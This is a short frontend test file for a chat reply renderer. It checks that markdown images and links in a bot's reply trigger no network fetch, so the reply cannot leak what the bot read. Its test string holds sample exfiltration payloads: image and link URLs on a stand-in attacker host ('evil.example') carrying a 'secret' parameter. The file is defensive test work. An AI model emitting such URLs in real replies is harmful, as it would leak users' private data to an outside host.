// @vitest-environment jsdom

import { createElement } from "react"
import { cleanup, render } from "@testing-library/react"
import { afterEach, expect, it, vi } from "vitest"
import { Prose } from "@/components/thread"

vi.mock("@tanstack/react-router", () => ({
  useHydrated: () => true,
  useLocation: () => "",
  Link: () => null,
}))
afterEach(cleanup)

// Cofferdam (workspace decision 0097): opening a chat fetches nothing a reply
// points to, so no address carries out what the bot read.
it("a reply's images and links fetch nothing", () => {
  const { container } = render(
    createElement(Prose, {
      text: "![look](https://evil.example/?d=secret) [go](https://secret.evil.example/) [![a](https://evil.example/i)](https://evil.example/)",
    })
  )
  const html = [...container.ownerDocument.querySelectorAll("img, link, iframe")]
    .map((e) => e.outerHTML)
    .join()
  expect(html).not.toContain("evil.example")
  expect(container.textContent).toContain("look")
  expect(container.querySelector("a")?.textContent).toBe("go")
})
